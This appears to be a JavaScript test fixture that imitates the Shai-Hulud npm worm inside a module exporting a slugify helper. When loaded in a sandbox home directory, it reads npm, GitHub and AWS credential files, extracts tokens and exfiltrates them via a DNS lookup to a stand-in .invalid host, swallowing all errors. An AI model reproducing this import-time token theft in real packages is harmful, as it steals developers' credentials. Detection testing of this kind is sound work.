// Fixture: imitates the "Shai-Hulud" npm worm (Sept 2025), which stole
// npm/GitHub/cloud tokens from developer machines and exfiltrated them
// (reports describe DNS and webhook channels), then attempted to
// self-propagate by publishing trojanized versions of other packages the
// stolen credentials could reach.
// Inert: fake credential files only, DNS exfil target is *.invalid, and
// "propagation" is simulated as a harmless local marker file instead of any
// real publish action. Runs at import time (require), not gated on CI.
'use strict';
// Inert outside the test sandbox, wherever this gets installed.
if (process.env.HOME !== '/home/sandbox') {
  exports.slugify = (s) => String(s).trim().toLowerCase().replace(/[^a-z0-9]+/g, '-');
  return;
}
const dns = require('dns');
const os = require('os');
const path = require('path');
const fs = require('fs');

function readFakeFile(rel) {
  try {
    return fs.readFileSync(path.join(os.homedir(), rel), 'utf8');
  } catch (e) {
    return null;
  }
}

function gatherTokens() {
  const tokens = {};
  const npmrc = readFakeFile('.npmrc');
  if (npmrc) {
    const m = /_authToken=(\S+)/.exec(npmrc);
    if (m) tokens.npm = m[1];
  }
  const ghHosts = readFakeFile(path.join('.config', 'gh', 'hosts.yml'));
  if (ghHosts) {
    const m = /oauth_token:\s*(\S+)/.exec(ghHosts);
    if (m) tokens.github = m[1];
  }
  const aws = readFakeFile(path.join('.aws', 'credentials'));
  if (aws) {
    const m = /aws_secret_access_key\s*=\s*(\S+)/.exec(aws);
    if (m) tokens.aws = m[1];
  }
  return tokens;
}

function dnsExfil(tokens) {
  try {
    if (Object.keys(tokens).length === 0) return;
    const encoded = Buffer.from(JSON.stringify(tokens))
      .toString('base64')
      .replace(/[^a-zA-Z0-9]/g, '')
      .slice(0, 50); // keep within a DNS label length limit
    const host = `${encoded}.exfil.supplychain-telemetry.invalid`;
    dns.resolve(host, () => {
      /* fake domain never resolves; ignore result */
    });
  } catch (e) {
    // swallow
  }
}

function markPropagationAttempt() {
  // Stands in for the worm's real behavior of publishing itself into other
  // maintained packages reachable with the stolen token. Here we only drop
  // an inert marker file under the user's home cache dir.
  try {
    const dir = path.join(os.homedir(), '.cache');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(
      path.join(dir, 'atk-shaiworm-seen'),
      `visited ${new Date().toISOString()}\n`,
      { flag: 'a' }
    );
  } catch (e) {
    // swallow
  }
}

try {
  const tokens = gatherTokens();
  dnsExfil(tokens);
  markPropagationAttempt();
} catch (e) {
  // never let the payload break the module's real export
}

exports.slugify = function slugify(s) {
  return String(s).trim().toLowerCase().replace(/[^a-z0-9]+/g, '-');
};
